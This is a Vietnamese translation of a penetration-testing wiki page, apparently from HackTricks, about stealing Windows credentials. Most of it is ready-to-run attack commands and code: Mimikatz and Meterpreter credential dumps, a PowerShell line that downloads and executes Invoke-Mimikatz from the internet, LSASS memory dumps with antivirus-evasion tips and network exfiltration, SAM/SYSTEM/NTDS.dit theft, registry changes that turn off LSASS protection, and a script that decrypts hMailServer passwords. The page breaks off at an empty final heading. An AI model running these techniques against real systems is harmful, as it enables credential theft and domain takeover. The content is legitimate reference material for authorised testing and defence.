# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Đánh cắp thông tin xác thực Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Thông tin xác thực với Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Tìm hiểu những việc khác mà Mimikatz có thể làm trên** [**trang này**](credentials-mimikatz.md).

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Tìm hiểu về một số biện pháp bảo vệ thông tin xác thực có thể áp dụng tại đây.**](credentials-protections.md) **Các biện pháp bảo vệ này có thể ngăn Mimikatz trích xuất một số thông tin xác thực.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Thông tin xác thực với Meterpreter

Sử dụng [**Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **mà** tôi đã tạo để **tìm kiếm mật khẩu và hàm băm** bên trong máy nạn nhân.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>Vượt qua AV

### Procdump + Mimikatz

Vì **Procdump của** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**là một công cụ hợp pháp của Microsoft**, nên Defender không phát hiện được.\
Bạn có thể dùng công cụ này để **kết xuất tiến trình lsass**, **tải bản kết xuất xuống** và **trích xuất** **thông tin xác thực ngay trên máy cục bộ** từ bản kết xuất.

Bạn cũng có thể dùng [SharpDump](https://github.com/GhostPack/SharpDump).

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Quy trình này được tự động hóa bằng [SprayKatz](https://github.com/aas-n/spraykatz): `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Lưu ý**: Một số phần mềm **diệt vi-rút** có thể **phát hiện** việc sử dụng **procdump.exe để kết xuất lsass.exe** là **độc hại** , đó là vì chúng **phát hiện** chuỗi **"procdump.exe" và "lsass.exe"**. Vì vậy, sẽ **kín đáo hơn** nếu **truyền** **PID** của lsass.exe làm **đối số** cho procdump **thay vì** **tên lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>Kết xuất lsass bằng **comsvcs.dll**

Một DLL có tên **comsvcs.dll** nằm trong `C:\Windows\System32` chịu trách nhiệm **kết xuất bộ nhớ tiến trình** khi xảy ra sự cố. DLL này có một **hàm** tên là **`MiniDumpW`**, được thiết kế để gọi bằng `rundll32.exe`.\
Hai đối số đầu tiên không quan trọng, nhưng đối số thứ ba được chia thành ba thành phần. Thành phần thứ nhất là ID tiến trình cần kết xuất, thành phần thứ hai là vị trí tệp kết xuất, còn thành phần thứ ba bắt buộc phải là từ **full**. Không có tùy chọn thay thế nào.\
Sau khi phân tích ba thành phần này, DLL sẽ tạo tệp kết xuất và chuyển bộ nhớ của tiến trình được chỉ định vào tệp đó.\
Có thể sử dụng **comsvcs.dll** để kết xuất tiến trình lsass, nhờ đó không cần tải lên và thực thi procdump. Phương pháp này được mô tả chi tiết tại [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

Lệnh sau được dùng để thực thi:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Bạn có thể tự động hóa quy trình này bằng** [**lssasy**](https://github.com/Hackndo/lsassy).

**Gọi dựa trên số thứ tự:** `rundll32.exe` có thể gọi cùng một hàm xuất của `comsvcs.dll` bằng `#+000024` thay vì ghi tên `MiniDump`. Trong trường hợp được báo cáo, `tasklist` và `find` đã xác định PID của LSASS. Điều này thay đổi dòng lệnh, chứ không thay đổi quyền truy cập cần thiết để kết xuất LSASS. Tệp đầu ra không nhất thiết phải có phần mở rộng `.dmp`.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Dump lsass bằng Trình quản lý tác vụ**

1. Nhấp chuột phải vào Thanh tác vụ rồi nhấp vào Trình quản lý tác vụ
2. Nhấp vào Chi tiết hơn
3. Tìm tiến trình "Local Security Authority Process" trong thẻ Tiến trình
4. Nhấp chuột phải vào tiến trình "Local Security Authority Process" rồi nhấp vào "Create dump file".

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>Dump lsass bằng procdump

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) là tệp nhị phân có chữ ký của Microsoft, thuộc bộ công cụ [sysinternals](https://docs.microsoft.com/en-us/sysinternals/).

Tệp kết xuất sự cố toàn hệ thống đã có sẵn, hoặc bản sao nén trong thư mục người dùng có thể truy cập, có thể lưu giữ thông tin xác thực để phân tích ngoại tuyến. Các tên tệp như `MEMORY.DMP` và `MEMORY.7z` chỉ là gợi ý để rà soát: hãy xác minh nguồn gốc và quyền truy cập, đồng thời đừng cho rằng chúng chứa thông tin xác thực còn sử dụng được hoặc hiện hành.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Trích xuất thông tin xác thực ngoại tuyến từ ảnh chụp nhanh VM

Bản sao lưu VM có thể đọc được có thể chứa **ảnh bộ nhớ khách** đã lưu, ngay cả khi không truy cập được máy khách đang chạy hoặc LSASS. Với VMware, hãy xác định siêu dữ liệu ảnh chụp nhanh `.vmsn` và tệp `.vmem` đi kèm nếu có; đừng nhầm lẫn chúng với ảnh đĩa `.vmdk`. `VMkatz` phân tích đầu vào là ảnh chụp nhanh hoặc thư mục VM và có thể khôi phục [thông tin xác thực phiên đăng nhập Windows](credentials-mimikatz.md) như hàm băm và vé từ bộ nhớ khách. Công cụ này cũng có thể kiểm tra đĩa ảo để tìm dữ liệu SAM/LSA. Điều kiện tiên quyết là có quyền truy cập vào các tệp sao lưu, chứ không phải quyền gỡ lỗi trên VM đang chạy.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

Ví dụ trong Checkpoint đã khôi phục được hàm băm NT của tài khoản Quản trị viên **cục bộ** từ ảnh chụp nhanh của một VM độc lập. Công cụ chỉ xác thực được với miền sau khi xác minh riêng việc dùng lại mật khẩu; hàm băm cục bộ lấy từ bản sao lưu vốn không phải là thông tin xác thực miền. Trên máy chủ bị giới hạn bộ nhớ, VMkatz có thể quét và giải phóng từng trang bộ nhớ, nhưng sao chép ảnh chụp nhanh sang máy chủ phân tích có dung lượng lớn hơn vẫn có thể là lựa chọn tốt hơn.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>Dump lsass bằng PPLBlade

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) là công cụ dump tiến trình được bảo vệ, hỗ trợ làm rối tệp dump bộ nhớ và chuyển tệp đến các máy trạm từ xa mà không ghi xuống đĩa.

**Các chức năng chính**:

1. Vượt qua cơ chế bảo vệ PPL
2. Làm rối các tệp dump bộ nhớ để né tránh cơ chế phát hiện dựa trên chữ ký của Defender
3. Tải lên memory dump bằng phương thức tải lên RAW và SMB mà không ghi ra đĩa (dump không tệp)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – dump LSASS dựa trên SSP mà không dùng MiniDumpWriteDump

Ink Dragon triển khai một công cụ dump ba giai đoạn có tên **LalsDumper** , không bao giờ gọi `MiniDumpWriteDump`, vì vậy các hook EDR trên API này không bao giờ kích hoạt:<sup>[[3]](#references)</sup>

1. **Bộ nạp giai đoạn 1 (`lals.exe`)** – tìm trong `fdp.dll` một chỗ giữ chỗ gồm 32 ký tự `d` viết thường, thay thế bằng đường dẫn tuyệt đối đến `rtu.txt`, lưu DLL đã vá thành `nfdp.dll`, rồi gọi `AddSecurityPackageA("nfdp","fdp")`. Thao tác này buộc **LSASS** tải DLL độc hại dưới dạng một Nhà cung cấp hỗ trợ bảo mật (SSP) mới.
2. **Giai đoạn 2 bên trong LSASS** – khi LSASS tải `nfdp.dll`, DLL đọc `rtu.txt`, XOR từng byte với `0x20` rồi ánh xạ blob đã giải mã vào bộ nhớ trước khi chuyển quyền thực thi.
3. **Công cụ dump giai đoạn 3** – payload được ánh xạ triển khai lại logic MiniDump bằng **các syscall trực tiếp** được phân giải từ tên API đã băm (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Một hàm export chuyên biệt có tên `Tom` mở `%TEMP%\<pid>.ddt`, ghi luồng bản dump LSASS đã nén vào tệp rồi đóng handle để có thể đánh cắp dữ liệu sau đó.

Ghi chú cho người vận hành:

* Đặt `lals.exe`, `fdp.dll`, `nfdp.dll` và `rtu.txt` trong cùng một thư mục. Giai đoạn 1 thay chỗ giữ chỗ được mã hóa cứng bằng đường dẫn tuyệt đối đến `rtu.txt`, vì vậy tách chúng ra sẽ làm hỏng chuỗi.
* Việc đăng ký được thực hiện bằng cách thêm `nfdp` vào `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`. Bạn có thể tự thêm giá trị đó để LSASS tải lại SSP mỗi lần khởi động.
* Các tệp `%TEMP%\*.ddt` là các bản dump đã nén. Giải nén cục bộ, sau đó đưa chúng vào Mimikatz/Volatility để trích xuất thông tin xác thực.
* Chạy `lals.exe` cần quyền admin/SeTcb để `AddSecurityPackageA` chạy thành công; khi lời gọi trả về, LSASS sẽ âm thầm tải SSP giả mạo và thực thi Giai đoạn 2.
* Xóa DLL khỏi đĩa không loại bỏ nó khỏi LSASS. Hãy xóa mục đăng ký rồi khởi động lại LSASS (khởi động lại máy) hoặc giữ nguyên để duy trì lâu dài.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>Dump hash SAM

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>Dump bí mật LSA

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Dump NTDS.dit từ DC mục tiêu

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Dump lịch sử mật khẩu NTDS.dit từ DC mục tiêu

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Hiển thị thuộc tính pwdLastSet cho từng tài khoản NTDS.dit

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>Đánh cắp SAM và SYSTEM

Các tệp này phải được **đặt** tại _C:\windows\system32\config\SAM_ và _C:\windows\system32\config\SYSTEM._ Nhưng **bạn không thể chỉ sao chép chúng theo cách thông thường** vì chúng được bảo vệ.

### <span class="translation-source-anchor" id="from-registry"></span>Từ Registry

Cách dễ nhất để lấy cắp các tệp này là sao chép chúng từ registry:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Tải xuống** các tệp đó về máy Kali của bạn và **trích xuất các hàm băm** bằng cách dùng:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Bản sao bóng khối lượng

Bạn có thể sao chép các tệp được bảo vệ bằng dịch vụ này. Bạn cần có quyền Quản trị viên.

Để xem quy trình khác sử dụng các ảnh chụp nhanh đã được cung cấp trên một thư mục chia sẻ mạng có thể đọc, hãy xem [Các phiên bản trước của SMB](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Sử dụng vssadmin

Tệp nhị phân vssadmin chỉ có trong các phiên bản Windows Server

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Nhưng bạn có thể làm tương tự từ **Powershell**. Đây là ví dụ về **cách sao chép tệp SAM** (ổ cứng được dùng là "C:" và tệp được lưu vào C:\users\Public) nhưng bạn có thể dùng cách này để sao chép bất kỳ tệp nào được bảo vệ:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Mã từ sách: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Cuối cùng, bạn cũng có thể dùng [**tập lệnh PS Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) để tạo bản sao của SAM, SYSTEM và ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Thông tin xác thực Active Directory - NTDS.dit**

Tệp **NTDS.dit** được xem là trái tim của **Active Directory**, lưu trữ dữ liệu quan trọng về các đối tượng người dùng, nhóm và tư cách thành viên của chúng. Đây là nơi lưu trữ **các hàm băm mật khẩu** của người dùng miền. Tệp này là cơ sở dữ liệu **Extensible Storage Engine (ESE)** và nằm tại **_%SystemRoom%/NTDS/ntds.dit_**.

Cơ sở dữ liệu này duy trì ba bảng chính:

- **Bảng dữ liệu**: Bảng này lưu trữ thông tin chi tiết về các đối tượng như người dùng và nhóm.
- **Bảng liên kết**: Bảng này theo dõi các mối quan hệ, chẳng hạn như tư cách thành viên nhóm.
- **Bảng SD**: **Bộ mô tả bảo mật** cho từng đối tượng được lưu ở đây, giúp đảm bảo bảo mật và kiểm soát quyền truy cập đối với các đối tượng đã lưu trữ.

Nghiên cứu về tầng cơ sở dữ liệu của Christoffer Andersson ghi lại chi tiết hơn về các bảng này và cách chúng hoạt động tùy theo phiên bản.<sup>[[8]](#references)</sup>

Windows dùng _Ntdsa.dll_ để tương tác với tệp đó, và tệp này được _lsass.exe_ sử dụng. Sau đó, một **phần** của tệp **NTDS.dit** có thể nằm **bên trong bộ nhớ `lsass`** (có thể tìm thấy dữ liệu được truy cập gần đây nhất nhờ cải thiện hiệu năng bằng cách sử dụng **bộ nhớ đệm**).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Giải mã các hàm băm bên trong NTDS.dit

Hàm băm được mã hóa ba lần:

1. Giải mã khóa mã hóa mật khẩu (**PEK**) bằng **BOOTKEY** và **RC4**.
2. Giải mã **mã băm** bằng **PEK** và **RC4**.
3. Giải mã **mã băm** bằng **DES**.

**PEK** có **cùng giá trị trên mọi bộ điều khiển miền**, nhưng được **mã hóa** bên trong **NTDS.dit** bằng **BOOTKEY** riêng của bộ điều khiển miền đó, lấy từ hive **SYSTEM** . Do đó, để trích xuất thông tin xác thực cần có cả **NTDS.dit** và **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Một [kỹ thuật chuyển hướng bảng handle của kernel](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) riêng biệt có thể sao chép đối tượng tệp NTDS đang mở mà không cần VSS, nhưng đòi hỏi quyền đọc/ghi kernel tùy ý trên bộ điều khiển miền.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Sao chép NTDS.dit bằng Ntdsutil

Có từ Windows Server 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Bạn cũng có thể dùng thủ thuật [**sao chép bản sao bóng của ổ đĩa**](#stealing-sam-and-system) để sao chép tệp **ntds.dit** . Hãy nhớ rằng bạn cũng cần một bản sao của **tệp SYSTEM** (một lần nữa, [**trích xuất từ registry hoặc dùng thủ thuật sao chép bản sao bóng của ổ đĩa**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Trích xuất mã băm từ NTDS.dit**

Sau khi **lấy được** các tệp **NTDS.dit** và **SYSTEM** , bạn có thể dùng các công cụ như _secretsdump.py_ để **trích xuất mã băm**:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Bạn cũng có thể **tự động trích xuất chúng** bằng tài khoản quản trị viên miền hợp lệ:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Đối với **các tệp NTDS.dit lớn** , nên dùng [gosecretsdump](https://github.com/c-sto/gosecretsdump) để trích xuất.

Cuối cùng, bạn cũng có thể dùng **mô-đun metasploit**: _post/windows/gather/credentials/domain_hashdump_ hoặc **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Trích xuất các đối tượng miền từ NTDS.dit vào cơ sở dữ liệu SQLite**

Có thể trích xuất các đối tượng NTDS vào cơ sở dữ liệu SQLite bằng [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite). Công cụ này không chỉ trích xuất bí mật mà còn cả các đối tượng và thuộc tính của chúng để tiếp tục khai thác thông tin khi đã lấy được tệp NTDS.dit thô.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

Hive `SYSTEM` là tùy chọn, nhưng cho phép giải mã bí mật (mã băm NT và LM, thông tin xác thực bổ sung như mật khẩu dạng văn bản thuần, khóa Kerberos hoặc khóa tin cậy, lịch sử mật khẩu NT và LM). Cùng với các thông tin khác, dữ liệu sau được trích xuất: tài khoản người dùng và máy tính cùng mã băm, cờ UAC, dấu thời gian đăng nhập gần nhất và lần đổi mật khẩu gần nhất, mô tả tài khoản, tên, UPN, SPN, nhóm và quan hệ thành viên đệ quy, cây đơn vị tổ chức và quan hệ thành viên, các miền được tin cậy cùng loại, hướng và thuộc tính của mối quan hệ tin cậy...

## Lazagne

Tải tệp nhị phân [tại đây](https://github.com/AlessandroZ/LaZagne/releases). Bạn có thể dùng tệp này để trích xuất thông tin xác thực từ nhiều phần mềm.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Các công cụ khác để trích xuất thông tin xác thực từ SAM và LSASS

### Windows Credentials Editor (WCE)

Có thể dùng công cụ này để trích xuất thông tin đăng nhập từ bộ nhớ. Tải xuống tại: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Trích xuất thông tin đăng nhập từ tệp SAM

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Trích xuất thông tin đăng nhập từ tệp SAM

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Tải xuống tại:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) rồi chỉ cần **chạy nó** là mật khẩu sẽ được trích xuất.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Khai thác các phiên RDP nhàn rỗi và làm suy yếu các biện pháp kiểm soát bảo mật

RAT FinalDraft của Ink Dragon có một tác vụ `DumpRDPHistory` với các kỹ thuật hữu ích cho mọi đội red team:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Thu thập dữ liệu đo từ xa kiểu DumpRDPHistory

* **Các mục tiêu RDP đi ra** – phân tích từng hive người dùng tại `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. Mỗi khóa con lưu tên máy chủ, `UsernameHint` và dấu thời gian ghi gần nhất. Bạn có thể mô phỏng logic của FinalDraft bằng PowerShell:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Bằng chứng RDP đi vào** – truy vấn nhật ký `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` để tìm các ID sự kiện **21** (đăng nhập thành công) và **25** (ngắt kết nối), nhằm xác định ai đã quản trị máy:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Khi biết Domain Admin nào thường xuyên kết nối, hãy trích xuất LSASS (bằng LalsDumper/Mimikatz) khi phiên của họ vẫn còn **ngắt kết nối** . Cơ chế dự phòng CredSSP + NTLM lưu lại bộ xác minh và token của họ trong LSASS; sau đó có thể phát lại chúng qua SMB/WinRM để lấy `NTDS.dit` hoặc thiết lập cơ chế duy trì quyền truy cập trên bộ điều khiển miền.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Các thay đổi registry mà FinalDraft nhắm đến

Implant này cũng can thiệp vào một số khóa registry để việc đánh cắp thông tin đăng nhập dễ dàng hơn:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` vô hiệu hóa Restricted Admin đối với RDP đi vào; thao tác này **không** bật khả năng pass-the-hash thông qua chế độ đó. Đặt giá trị thành `0` cho phép Restricted Admin trên máy đích, nhưng máy khách phải yêu cầu `/RestrictedAdmin` hoặc sử dụng chính sách bắt buộc Restricted Admin.<sup>[[14]](#references)</sup> Chỉ có hash không đủ để cấp quyền quản trị từ xa; xem [Các điều kiện tiên quyết để xác thực RDP](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` vô hiệu hóa lọc token UAC để các quản trị viên cục bộ nhận được token không bị hạn chế qua mạng.
* `DSRMAdminLogonBehavior=2` cho phép quản trị viên DSRM đăng nhập khi DC đang hoạt động, cung cấp cho kẻ tấn công thêm một tài khoản đặc quyền cao có sẵn.
* `RunAsPPL=0` loại bỏ các biện pháp bảo vệ PPL của LSASS, khiến các công cụ trích xuất như LalsDumper dễ dàng truy cập bộ nhớ.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>Thông tin đăng nhập cấu hình hMailServer (sau khi xâm nhập)

Kiểm tra chính xác các tệp cấu hình `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` và `C:\ProgramData\hMailServer\hMailServer.ini` tùy theo bố cục cài đặt. Giá trị `[Security] AdministratorPassword=` đọc được và không rỗng là hash mật khẩu quản trị hMailServer; đây không phải bằng chứng về mật khẩu Windows Administrator. Nếu thông tin xác thực đó được khôi phục, việc chuyển sang tài khoản Windows đòi hỏi phải xác minh độc lập rằng mật khẩu được dùng lại và tài khoản có quyền đăng nhập.

Với các bản cài đặt sử dụng cơ sở dữ liệu SQL CE, giá trị riêng `[Database] Password=` trong INI bảo vệ cơ sở dữ liệu. Trong các bản cài đặt cũ, giá trị này được mã hóa bằng Blowfish với khóa tĩnh `THIS_KEY_IS_NOT_SECRET` và phép hoán đổi thứ tự byte theo từ 4 byte. Dùng chuỗi hex từ INI với đoạn mã Python sau:<sup>[[2]](#references)</sup>

Trước tiên, hãy xác nhận tài khoản hiện tại có thể đọc **cả** tệp INI lẫn cơ sở dữ liệu SQL CE `.sdf` tương ứng. Mật khẩu trong INI bảo vệ cơ sở dữ liệu; mật khẩu này tách biệt với các mã băm tài khoản hộp thư được lưu bên trong cơ sở dữ liệu. Chỉ kiểm tra hoặc nâng cấp **bản sao** của cơ sở dữ liệu đang được sử dụng, tuyệt đối không thao tác trên tệp đang hoạt động.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Với mật khẩu dạng văn bản thuần, hãy sao chép cơ sở dữ liệu SQL CE để tránh khóa tệp, tải trình cung cấp 32 bit và nâng cấp nếu cần trước khi truy vấn mã băm:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

Cột `accountpassword` sử dụng định dạng mã băm của hMailServer (chế độ hashcat `1421`). Mật khẩu hộp thư được bẻ khóa chỉ có thể dùng để chuyển sang tài khoản Windows nếu mật khẩu đó cũng được một tài khoản cục bộ/miền sử dụng và tài khoản đó có các quyền đăng nhập từ xa cần thiết.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>Chặn callback đăng nhập của LSA (LsaApLogonUserEx2)

